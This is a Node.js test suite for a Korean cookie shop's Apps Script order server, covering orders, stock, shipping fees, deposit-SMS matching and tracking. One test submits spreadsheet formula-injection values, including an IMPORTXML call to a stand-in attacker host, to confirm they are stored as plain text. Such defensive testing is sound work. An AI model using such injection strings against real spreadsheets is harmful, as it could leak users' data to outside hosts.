'use strict';
// 주문 서버(apps-script/Code.gs) 로직 테스트 — 실행: node --test dev/*.test.js
const test = require('node:test');
const assert = require('node:assert/strict');
const { createGasEnv } = require('./gas-mock');

function freshEnv(opts) {
  const env = createGasEnv(opts);
  env.call('setup');
  env.setSetting('계좌번호', '3333-12-3456789');
  env.setSetting('예금주', '김사장');
  // 아래 테스트들은 '배송비 4,000원 고정' 기준으로 계산해요 (무료배송·제주는 따로 테스트)
  env.setSetting('배송비', '4000');
  env.setSetting('무료배송기준', '');
  return env;
}

const BASE = {
  action: 'order',
  name: '김민지',
  phone: '010-1234-5678',
  address: '서울시 마포구 쿠키로 12, 3층',
  request: '리본 포장 부탁드려요',
  agree: true,
};
let ridSeq = 0;
function order(env, patch = {}) {
  const items = patch.items || [{ code: 'C1', qty: 1 }];
  return env.post({ ...BASE, rid: 'rid-' + (++ridSeq), ...patch, items });
}
function deposit(env, text, key) {
  return env.post({ text }, { action: 'deposit', key: key === undefined ? env.depositKey() : key });
}
const paidNos = (env) => env.sheet('입금확인').rowsAsObjects().map((r) => r['주문번호']);
const stockOf = (env, code) => env.sheet('상품').rowsAsObjects().find((p) => p['상품코드'] === code)['재고'];
const orderRow = (env, no) => env.sheet('주문접수').rowsAsObjects().find((o) => o['주문번호'] === no);

test.afterEach(() => {});

test('처음 설정: 시트 5개, 입금확인키, 시간대, 메뉴', () => {
  const env = createGasEnv();
  env.call('setup');
  const names = env.ss.getSheets().map((s) => s.getName());
  assert.deepEqual(names.sort(), ['상품', '설정', '입금문자기록', '입금확인', '주문접수'].sort());
  assert.equal(env.ss.getSpreadsheetTimeZone(), 'Asia/Seoul');
  const key = env.depositKey();
  assert.match(key, /^[0-9a-f]{20}$/);
  assert.equal(env.sheet('상품').rowsAsObjects().length, 4);
  assert.equal(env.ui.alerts.length, 0, '편집기에서 실행할 때 확인 창으로 멈추면 안 됨');
  assert.ok(env.logs.some((l) => l.includes(key)), '실행 로그에 입금확인키가 보여야 함');
  assert.ok(env.ss.toasts.some((t) => t.includes('처음 설정이 끝났어요')));

  // 두 번 실행해도 중복·초기화 없음
  env.setSetting('배송비', '3000');
  env.call('setup');
  assert.equal(env.depositKey(), key);
  assert.equal(env.getSetting('배송비'), '3000');
  assert.equal(env.sheet('설정').rowsAsObjects().length, 10);
  assert.equal(env.getSetting('제주배송비'), '4500');
  assert.equal(env.getSetting('무료배송기준'), '100000');
  assert.equal(env.getSetting('택배사'), '로젠택배');
  assert.equal(env.sheet('상품').rowsAsObjects().length, 4);

  env.call('onOpen');
  assert.equal(env.ui.menus[0].name, '🍪 쿠키가게');
  assert.deepEqual(env.ui.menus[0].items.map((i) => i[1]), ['menuSetup', 'menuManualDeposit', 'startNewSeason']);
  env.call('menuSetup');
  assert.ok(env.ui.alerts.at(-1).includes(key), '메뉴에서 누르면 확인 창에 입금확인키');
});

test('편집기에서 실행해 알림창을 못 띄워도 setup 은 끝까지 됨', () => {
  const env = createGasEnv({ uiThrows: true });
  env.call('setup');
  assert.ok(env.sheet('주문접수'));
  assert.ok(env.logs.some((l) => l.includes('처음 설정이 끝났어요')));
});

test('설정 칸에 숫자만 적힌 계좌번호도 글자 그대로 유지', () => {
  const env = freshEnv();
  env.setSetting('계좌번호', '3333012345678');
  assert.equal(env.get({ action: 'shop' }).bank.account, '3333012345678');
});

test('사이트 첫 화면 정보(shop)', () => {
  const env = freshEnv();
  const shop = env.get({ action: 'shop' });
  assert.equal(shop.ok, true);
  assert.equal(shop.open, true);
  assert.equal(shop.shippingFee, 4000);
  assert.deepEqual(shop.bank, { name: '카카오뱅크', account: '3333-12-3456789', holder: '김사장' });
  assert.equal(shop.carrier, '로젠택배');
  assert.deepEqual(shop.products.map((p) => p.code), ['C1', 'C2', 'C3', 'C4']);
  assert.equal(shop.products[0].remaining, 50);
  assert.equal(shop.products[2].remaining, null, '재고 칸이 비면 무제한(null)');

  // 판매 '아니오' 상품은 안 보임
  env.sheet('상품').getRange(3, 2).setValue('아니오');
  assert.deepEqual(env.get({ action: 'shop' }).products.map((p) => p.code), ['C1', 'C3', 'C4']);

  // 가격을 '3,500원'처럼 적어도 숫자로 읽음, 미완성 줄은 건너뜀
  env.sheet('상품').getRange(2, 5).setValue('3,800원');
  env.sheet('상품').getRange(6, 1, 1, 3).setValues([['C5', '예', '']]);
  const s2 = env.get({ action: 'shop' });
  assert.equal(s2.products[0].price, 3800);
  assert.equal(s2.products.length, 3);
});

test('주문 마감: 직접 마감 / 마감일시 지남 / 마감일시 전', () => {
  const env = freshEnv();
  env.setSetting('주문받기', '아니오');
  let shop = env.get({ action: 'shop' });
  assert.equal(shop.open, false);
  assert.equal(shop.closedReason, 'manual');
  assert.equal(order(env).code, 'CLOSED');

  env.setSetting('주문받기', '예');
  env.setSetting('주문마감일시', '2020-12-20 23:59');
  shop = env.get({ action: 'shop' });
  assert.equal(shop.open, false);
  assert.equal(shop.closedReason, 'deadline');
  assert.equal(order(env).code, 'CLOSED');

  env.setSetting('주문마감일시', '2099-12-20 18:30');
  shop = env.get({ action: 'shop' });
  assert.equal(shop.open, true);
  assert.equal(shop.deadline, '12월 20일 18:30');

  env.setSetting('주문마감일시', '2099.12.24');
  assert.equal(env.get({ action: 'shop' }).deadline, '12월 24일 23:59', '시간을 안 적으면 그날 23:59');
});

test('주문 접수: 주문번호, 금액, 재고 차감, 시트 기록', () => {
  const env = freshEnv();
  const res = order(env, { items: [{ code: 'C1', qty: 2 }, { code: 'C4', qty: 1 }, { code: 'C3', qty: 3 }], expectedTotal: 3500 * 2 + 18000 + 3000 * 3 + 4000 });
  assert.equal(res.ok, true, JSON.stringify(res));
  assert.equal(res.order.orderNo, 1);
  assert.equal(res.order.subtotal, 34000);
  assert.equal(res.order.shippingFee, 4000);
  assert.equal(res.order.total, 38000);
  assert.equal(res.order.bank.account, '3333-12-3456789');

  const row = orderRow(env, 1);
  assert.equal(row['상태'], '입금대기');
  assert.equal(row['입금자명'], '김민지');
  assert.equal(row['전화번호'], '010-1234-5678');
  assert.equal(row['주문내역'], '트리 슈가쿠키 ×2, 크리스마스 선물세트 (6개입) ×1, 눈꽃 아이싱쿠키 ×3');
  assert.equal(row['총금액'], 38000);
  assert.equal(row['요청사항'], '리본 포장 부탁드려요');
  assert.equal(Object.prototype.toString.call(row['주문일시']), '[object Date]');

  assert.equal(stockOf(env, 'C1'), 48);
  assert.equal(stockOf(env, 'C4'), 29);
  assert.equal(stockOf(env, 'C3'), '', '무제한 쿠키는 재고 칸 그대로');

  assert.equal(order(env).order.orderNo, 2);
  assert.equal(env.isLocked(), false);
});

test('주문 입력값 검사', () => {
  const env = freshEnv();
  const cases = [
    [{ name: '김' }, '성함'],
    [{ phone: '010-12' }, '전화번호'],
    [{ address: '서울' }, '주소'],
    [{ agree: false }, '동의'],
    [{ items: [] }, '1개 이상'],
    [{ items: [{ code: 'C1', qty: 0 }] }, '수량'],
    [{ items: [{ code: 'C1', qty: 1.5 }] }, '수량'],
    [{ items: [{ code: 'C1', qty: 60 }, { code: 'C1', qty: 40 }] }, '99개'],
    [{ website: 'http://spam' }, '접수하지 못했어요'],
  ];
  for (const [patch, word] of cases) {
    const res = order(env, patch);
    assert.equal(res.ok, false, JSON.stringify(patch));
    assert.equal(res.code, 'INVALID');
    assert.ok(res.message.includes(word), res.message);
  }
  assert.equal(order(env, { items: [{ code: 'ZZ', qty: 1 }] }).code, 'UNAVAILABLE');
  env.sheet('상품').getRange(2, 2).setValue('아니오');
  assert.equal(order(env, { items: [{ code: 'C1', qty: 1 }] }).code, 'UNAVAILABLE');
  assert.equal(env.sheet('주문접수').getLastRow(), 1, '실패한 주문은 기록되지 않음');
});

test('품절·재고 부족이면 주문 안 받고 재고도 그대로', () => {
  const env = freshEnv();
  env.sheet('상품').getRange(5, 6).setValue(1); // C4 재고 1개
  const res = order(env, { items: [{ code: 'C4', qty: 2 }] });
  assert.equal(res.code, 'SOLD_OUT');
  assert.ok(res.message.includes('1개까지만'));
  assert.equal(stockOf(env, 'C4'), 1);
  assert.equal(order(env, { items: [{ code: 'C4', qty: 1 }] }).ok, true);
  assert.equal(stockOf(env, 'C4'), 0);
  assert.equal(env.get({ action: 'shop' }).products.find((p) => p.code === 'C4').remaining, 0);
  const again = order(env, { items: [{ code: 'C4', qty: 1 }] });
  assert.equal(again.code, 'SOLD_OUT');
  assert.ok(again.message.includes('품절'));
});

test('무료배송 기준: 상품 금액이 기준 이상이면 배송비 0원', () => {
  const env = freshEnv();
  env.setSetting('배송비', '3500');
  env.setSetting('무료배송기준', '100000');
  const shop = env.get({ action: 'shop' });
  assert.equal(shop.shippingFee, 3500);
  assert.equal(shop.freeShippingOver, 100000);
  // 99,000원 → 배송비 3,500원
  let r = order(env, { items: [{ code: 'C2', qty: 33 }], expectedTotal: 99000 + 3500 });
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(r.order.shippingFee, 3500);
  assert.equal(r.order.total, 102500);
  // 정확히 100,000원 → 무료
  r = order(env, { items: [{ code: 'C1', qty: 20 }, { code: 'C2', qty: 10 }], expectedTotal: 100000 });
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(r.order.shippingFee, 0);
  assert.equal(r.order.total, 100000);
  // 기준을 비우면 다시 고정 배송비
  env.setSetting('무료배송기준', '');
  assert.equal(env.get({ action: 'shop' }).freeShippingOver, 0);
  r = order(env, { items: [{ code: 'C1', qty: 1 }], expectedTotal: 7000 });
  assert.equal(r.order.shippingFee, 3500);
});

test('제주도 주소면 제주 배송비, 제주도도 무료배송 기준 이상이면 0원', () => {
  const env = freshEnv();
  env.setSetting('배송비', '3500');
  env.setSetting('제주배송비', '4500');
  env.setSetting('무료배송기준', '100000');
  assert.equal(env.get({ action: 'shop' }).jejuShippingFee, 4500);
  const one = [{ code: 'C1', qty: 1 }]; // 3,500원
  // 우편번호로 판별
  let r = order(env, { address: '(63309) 제주특별자치도 제주시 첨단로 242', items: one, expectedTotal: 8000 });
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(r.order.shippingFee, 4500);
  // 우편번호 없이 주소 글자로 판별
  r = order(env, { address: '제주 서귀포시 중앙로 1', items: one, expectedTotal: 8000 });
  assert.equal(r.order.shippingFee, 4500);
  // 제주도라도 10만원 이상이면 무료
  r = order(env, { address: '(63309) 제주특별자치도 제주시 첨단로 242', items: [{ code: 'C1', qty: 20 }, { code: 'C2', qty: 10 }], expectedTotal: 100000 });
  assert.equal(r.order.shippingFee, 0);
  // 제주가 아니면 일반 배송비
  r = order(env, { address: '(04524) 서울특별시 중구 세종대로 110', items: one, expectedTotal: 7000 });
  assert.equal(r.order.shippingFee, 3500);
  // 화면이 제주 배송비를 모른 채 계산해 보내면 금액이 다르다고 알려줌
  r = order(env, { address: '(63309) 제주특별자치도 제주시 첨단로 242', items: one, expectedTotal: 7000 });
  assert.equal(r.code, 'PRICE_CHANGED');
  // 제주배송비 칸을 비우면 일반 배송비와 같음
  env.setSetting('제주배송비', '');
  assert.equal(env.get({ action: 'shop' }).jejuShippingFee, 3500);
  r = order(env, { address: '(63309) 제주특별자치도 제주시 첨단로 242', items: one, expectedTotal: 7000 });
  assert.equal(r.order.shippingFee, 3500);
});

test('제주도 주소 판별 함수', () => {
  const env = freshEnv();
  const j = (a) => env.call('isJeju_', a);
  assert.equal(j('(63000) 제주특별자치도 제주시'), true);
  assert.equal(j('(63644) 아무 주소'), true);
  assert.equal(j('(63645) 아무 주소'), false);
  assert.equal(j('(04524) 서울특별시 중구 세종대로 110'), false);
  assert.equal(j('제주시 애월읍 1'), true);
  assert.equal(j('서귀포시 중앙로 1'), true);
  assert.equal(j('경남 거제시 계룡로 1'), false);
  assert.equal(j(''), false);
});

test('그사이 가격이 바뀌면 PRICE_CHANGED (기록·재고 변화 없음)', () => {
  const env = freshEnv();
  const res = order(env, { items: [{ code: 'C1', qty: 1 }], expectedTotal: 3500 + 3000 });
  assert.equal(res.code, 'PRICE_CHANGED');
  assert.equal(env.sheet('주문접수').getLastRow(), 1);
  assert.equal(stockOf(env, 'C1'), 50);
  assert.equal(order(env, { items: [{ code: 'C1', qty: 1 }], expectedTotal: 7500 }).ok, true);
});

test('같은 주문서가 두 번 와도(재시도) 주문은 한 번만', () => {
  const env = freshEnv();
  const body = { ...BASE, rid: 'same-rid-123', items: [{ code: 'C1', qty: 2 }] };
  const a = env.post(body);
  const b = env.post(body);
  assert.equal(a.order.orderNo, 1);
  assert.equal(b.order.orderNo, 1);
  assert.equal(b.duplicate, true);
  assert.equal(b.order.total, a.order.total);
  assert.equal(env.sheet('주문접수').getLastRow(), 2);
  assert.equal(stockOf(env, 'C1'), 48);
});

test('손님이 적은 글자가 수식·숫자로 바뀌지 않음', () => {
  const env = freshEnv();
  const res = order(env, {
    name: '=HYPERLINK("x")',
    address: '+82 서울시 마포구 쿠키로 1',
    request: '=IMPORTXML("http://evil.example","//a")',
    phone: '01098765432',
  });
  assert.equal(res.ok, true);
  const sh = env.sheet('주문접수');
  assert.equal(sh.hasFormula(), false);
  const row = orderRow(env, 1);
  assert.equal(row['입금자명'], '=HYPERLINK("x")');
  assert.equal(row['요청사항'], '=IMPORTXML("http://evil.example","//a")');
  assert.equal(row['주소'], '+82 서울시 마포구 쿠키로 1');
  assert.equal(row['전화번호'], '010-9876-5432');
});

test('입금확인키가 틀리면 거절, 기록도 안 남김', () => {
  const env = freshEnv();
  order(env, { expectedTotal: 7500 });
  const res = deposit(env, '김민지 입금 7,500원', 'wrong-key');
  assert.equal(res.code, 'UNAUTHORIZED');
  assert.equal(deposit(env, '김민지 입금 7,500원', '').code, 'UNAUTHORIZED');
  assert.equal(env.sheet('입금문자기록').getLastRow(), 1);
  assert.equal(orderRow(env, 1)['상태'], '입금대기');
});

test('입금 문자 자동 매칭: 여러 은행 문자 모양', () => {
  const env = freshEnv();
  // 1: 김민지 7,500 / 2: 이서준 10,000 / 3: 홍길동 11,000 / 4: 박지훈 10,000
  order(env, { items: [{ code: 'C1', qty: 1 }] });
  order(env, { name: '이서준', phone: '010-2222-3333', items: [{ code: 'C2', qty: 2 }] });
  order(env, { name: '홍길동', phone: '010-4444-5555', items: [{ code: 'C1', qty: 2 }] });
  order(env, { name: '박지훈', phone: '010-6666-7777', items: [{ code: 'C3', qty: 2 }] });

  // 국민은행식 여러 줄
  let r = deposit(env, '[KB]12/02 14:30\n123456**789\n김민지\n입금\n7,500\n잔액1,234,567');
  assert.deepEqual(r, { ok: true, result: 'matched', orderNo: 1 });

  // 카카오뱅크식 한 줄 (정확한 모양은 실제 문자로 확인 필요)
  r = deposit(env, '[카카오뱅크] 이서준(1234) 12/02 15:01 입금 10,000원 잔액 152,000원');
  assert.equal(r.orderNo, 2);

  // 이름 일부를 *로 가린 문자
  r = deposit(env, '[Web발신]\n신한 12/02 16:20\n입금 11,000원\n홍*동\n잔액 520,000원');
  assert.equal(r.orderNo, 3);

  // 잔액이 주문금액과 같아도 잔액은 금액으로 안 봄
  r = deposit(env, '박지훈 입금 5,000원 잔액 10,000원');
  assert.equal(r.result, 'unmatched');
  assert.equal(orderRow(env, 4)['상태'], '입금대기');

  // 다른 사람 이름이면 매칭 안 됨
  assert.equal(deposit(env, '최영희 입금 10,000원').result, 'unmatched');
  // 출금 문자는 무시
  assert.equal(deposit(env, '[KB] 박지훈 출금 10,000원').result, 'ignored');

  assert.deepEqual(paidNos(env), [1, 2, 3]);
  const log = env.sheet('입금문자기록').rowsAsObjects();
  assert.equal(log.length, 6);
  assert.ok(log[0]['처리결과'].startsWith('✅'));
  assert.equal(log[0]['주문번호'], '1');
  assert.ok(log[3]['처리결과'].includes('직접 확인'));
  assert.equal(env.isLocked(), false);
});

test('같은 문자가 두 번 와도 한 번만 처리 (같은 사람 다른 주문이 있어도)', () => {
  const env = freshEnv();
  order(env); // 1: 김민지 7,500
  order(env); // 2: 김민지 7,500 (같은 번호로 두 번 주문)
  const text = '[KB]12/02 14:30 김민지 입금 7,500원 잔액 99,000원';
  assert.equal(deposit(env, text).orderNo, 1, '같은 사람이면 먼저 한 주문부터');
  assert.equal(deposit(env, text).result, 'duplicate');
  assert.equal(orderRow(env, 2)['상태'], '입금대기');
  assert.deepEqual(paidNos(env), [1]);
});

test('이름·금액이 같은 다른 손님이 둘이면 자동으로 고르지 않음', () => {
  const env = freshEnv();
  order(env, { phone: '010-1111-1111' });
  order(env, { phone: '010-2222-2222' });
  const r = deposit(env, '김민지 입금 7,500원');
  assert.equal(r.result, 'ambiguous');
  assert.equal(orderRow(env, 1)['상태'], '입금대기');
  assert.equal(orderRow(env, 2)['상태'], '입금대기');
  assert.ok(env.sheet('입금문자기록').rowsAsObjects()[0]['주문번호'].includes('1, 2'));
});

test('입금확인 시트는 입금 순서와 상관없이 주문번호 순, 운송장번호는 따라다님', () => {
  const env = freshEnv();
  order(env, { name: '가나다', phone: '010-1000-0001' });
  order(env, { name: '라마바', phone: '010-1000-0002' });
  order(env, { name: '사아자', phone: '010-1000-0003' });
  deposit(env, '사아자 입금 7,500원');
  deposit(env, '가나다 입금 7,500원 ');
  assert.deepEqual(paidNos(env), [1, 3]);
  // 3번 주문에 운송장번호 입력 (숫자로만)
  const sh = env.sheet('입금확인');
  sh.getRange(3, 10).setValue('6012345678901');
  deposit(env, '라마바 입금 7,500원');
  assert.deepEqual(paidNos(env), [1, 2, 3]);
  const rows = sh.rowsAsObjects();
  assert.equal(rows[2]['운송장번호'], '6012345678901');
  assert.equal(rows[2]['입금자명'], '사아자');
  assert.equal(rows[1]['운송장번호'], '');
  assert.equal(rows[0]['전화번호'], '010-1000-0001');
});

test('단축어가 폼 형식으로 보내도, 내용이 비어도 처리', () => {
  const env = freshEnv();
  order(env);
  const out = JSON.parse(env.context.doPost({
    parameter: { action: 'deposit', key: env.depositKey(), text: '김민지 입금 7,500원' },
    postData: { contents: 'text=...', type: 'application/x-www-form-urlencoded' },
  }).getContent());
  assert.equal(out.result, 'matched');

  const empty = deposit(env, '   ');
  assert.equal(empty.code, 'INVALID');
  const log = env.sheet('입금문자기록').rowsAsObjects();
  assert.ok(log[log.length - 1]['처리결과'].includes('비어 있음'));
});

test('사장님이 상태를 직접 바꾸면 입금확인 시트·재고가 맞춰짐', () => {
  const env = freshEnv();
  order(env, { items: [{ code: 'C1', qty: 2 }] }); // 1
  order(env, { name: '이서준', phone: '010-2222-3333', items: [{ code: 'C4', qty: 1 }, { code: 'C3', qty: 1 }] }); // 2
  assert.equal(stockOf(env, 'C1'), 48);
  assert.equal(stockOf(env, 'C4'), 29);

  const r2 = env.findOrderRow(2);
  env.userEdit('주문접수', r2, 3, '입금확인');
  assert.deepEqual(paidNos(env), [2]);
  assert.ok(orderRow(env, 2)['입금확인일시'], '입금확인일시가 채워짐');

  // 운송장 입력 후 취소 → 입금확인 시트에서 빠지고 재고 복구
  env.userEdit('주문접수', r2, 3, '취소');
  assert.deepEqual(paidNos(env), []);
  assert.equal(stockOf(env, 'C4'), 30);
  assert.equal(stockOf(env, 'C3'), '', '무제한 쿠키 재고 칸은 그대로');

  // 같은 취소를 또 적어도 재고가 두 번 늘지 않음
  env.userEdit('주문접수', r2, 3, '취소');
  assert.equal(stockOf(env, 'C4'), 30);

  // 취소를 풀면 재고를 다시 빼고, 입금대기로 돌리면 입금확인일시 지움
  env.userEdit('주문접수', r2, 3, '입금대기');
  assert.equal(stockOf(env, 'C4'), 29);
  assert.equal(orderRow(env, 2)['입금확인일시'], '');

  // 상태가 아닌 칸·다른 시트를 고치면 아무 일 없음
  env.userEdit('주문접수', r2, 11, '요청 바뀜');
  env.userEdit('상품', 2, 6, 10);
  assert.deepEqual(paidNos(env), []);

  // 여러 줄을 한 번에 붙여넣기
  env.userPaste('주문접수', 2, 3, [['입금확인'], ['입금확인']]);
  assert.deepEqual(paidNos(env), [1, 2]);
  assert.deepEqual(env.errors, []);
  assert.equal(env.isLocked(), false);
});

test('배송 조회: 이름+전화번호, 상태, 운송장번호', () => {
  const env = freshEnv();
  order(env); // 1
  order(env, { items: [{ code: 'C2', qty: 1 }] }); // 2 (같은 손님)
  order(env, { name: '이서준', phone: '010-2222-3333' }); // 3
  deposit(env, '김민지 입금 7,500원');
  env.sheet('입금확인').getRange(2, 10).setValue('6012345678901');

  let r = env.post({ action: 'track', name: '김 민지', phone: '01012345678' });
  assert.equal(r.ok, true);
  assert.equal(r.carrier, '로젠택배');
  assert.deepEqual(r.orders.map((o) => o.orderNo), [2, 1], '최근 주문부터');
  assert.equal(r.orders[1].status, '입금확인');
  assert.equal(r.orders[1].trackingNo, '6012345678901');
  assert.equal(r.orders[0].status, '입금대기');
  assert.equal(r.orders[0].trackingNo, '');
  assert.equal(r.orders[0].total, 7000);
  assert.match(r.orders[0].date, /^\d{4}-\d{2}-\d{2}$/);
  assert.equal(r.bank.account, '3333-12-3456789');

  // 전화번호가 다르면 안 보임
  assert.deepEqual(env.post({ action: 'track', name: '김민지', phone: '010-9999-9999' }).orders, []);
  assert.equal(env.post({ action: 'track', name: '', phone: '' }).code, 'INVALID');

  // 취소된 주문은 '취소'로 보임
  env.userEdit('주문접수', env.findOrderRow(2), 3, '취소');
  r = env.post({ action: 'track', name: '김민지', phone: '010-1234-5678' });
  assert.equal(r.orders[0].status, '취소');

  // 사장님이 전화번호를 숫자로 바꿔 적어 앞자리 0이 사라져도 조회됨
  env.sheet('주문접수').getRange(env.findOrderRow(3), 5).setValue('01022223333');
  assert.equal(env.post({ action: 'track', name: '이서준', phone: '010-2222-3333' }).orders.length, 1);
});

test('입금 문자 직접 넣기 메뉴', () => {
  const env = freshEnv();
  order(env);
  env.ui.promptQueue.push({ button: 'OK', text: '김민지 입금 7,500원' });
  env.call('menuManualDeposit');
  assert.ok(env.ui.alerts.at(-1).includes('주문번호 1번 입금확인 완료'));
  env.ui.promptQueue.push({ button: 'OK', text: '모르는사람 입금 1,000원' });
  env.call('menuManualDeposit');
  assert.ok(env.ui.alerts.at(-1).includes('찾지 못했어요'));
  env.ui.promptQueue.push({ button: 'CANCEL', text: '' });
  env.call('menuManualDeposit');
  assert.equal(env.sheet('입금문자기록').getLastRow(), 3);
});

test('새 기념일 시작: 주문 기록 보관, 번호 1번부터, 상품·설정 유지', () => {
  const env = freshEnv();
  order(env);
  order(env);
  deposit(env, '김민지 입금 7,500원');

  env.ui.alertAnswer = 'NO';
  env.call('startNewSeason');
  assert.equal(env.sheet('주문접수').getLastRow(), 3, '아니오를 누르면 그대로');

  env.ui.alertAnswer = 'YES';
  env.call('startNewSeason');
  const names = env.ss.getSheets().map((s) => s.getName());
  const archived = names.filter((n) => n.includes('_보관'));
  assert.equal(archived.length, 3);
  assert.equal(env.sheet('주문접수').getLastRow(), 1);
  assert.equal(env.sheet('입금확인').getLastRow(), 1);
  assert.equal(stockOf(env, 'C1'), 48);
  assert.equal(order(env).order.orderNo, 1);

  // 같은 날 한 번 더 해도 이름이 겹치지 않음
  env.call('startNewSeason');
  assert.equal(env.ss.getSheets().filter((s) => s.getName().includes('_보관')).length, 6);

  // 보관 시트를 고쳐도 아무 일 없음
  const oldOrders = env.ss.getSheets().find((s) => s.getName().startsWith('주문접수_보관'));
  env.context.onEdit({ range: oldOrders.getRange(2, 3), source: env.ss });
  assert.deepEqual(env.errors, []);
});

test('기타: 상태 확인 주소, 모르는 요청, 시트가 없을 때 안내', () => {
  const env = freshEnv();
  const health = env.get({});
  assert.equal(health.ok, true);
  assert.ok(health.version);
  assert.equal(env.post({ action: 'nope' }).code, 'UNKNOWN');
  assert.equal(env.post('this is not json').code, 'UNKNOWN');

  const bare = createGasEnv();
  const r = bare.get({ action: 'shop' });
  assert.equal(r.ok, false);
  assert.equal(r.code, 'SERVER_ERROR');
  assert.ok(r.message.includes('setup'));
});

test('금액 찾기 함수', () => {
  const env = freshEnv();
  const f = (s) => Array.from(env.call('extractAmounts_', s));
  assert.deepEqual(f('[KB]12/02 14:30\n123456**789\n김민지\n입금\n7,500\n잔액1,234,567'), [7500]);
  assert.deepEqual(f('입금 30,000 원 잔액 1,000,000 원'), [30000]);
  assert.deepEqual(f('3333-**-1234 홍길동 30000원 입금'), [30000]);
  assert.deepEqual(f('12/24 18:00 입금:15,500'), [15500]);
});

test('마감일시 읽기 함수', () => {
  const env = freshEnv();
  const iso = (s) => { const d = env.call('parseDateTime_', s); return d ? d.toISOString() : null; };
  assert.equal(iso('2026-12-20 23:59'), '2026-12-20T14:59:00.000Z');
  assert.equal(iso('2026.12.20'), '2026-12-20T14:59:59.000Z');
  assert.equal(iso('2026년 12월 20일 18시'), '2026-12-20T09:00:00.000Z');
  assert.equal(iso('다음주'), null);
  assert.equal(iso(''), null);
});
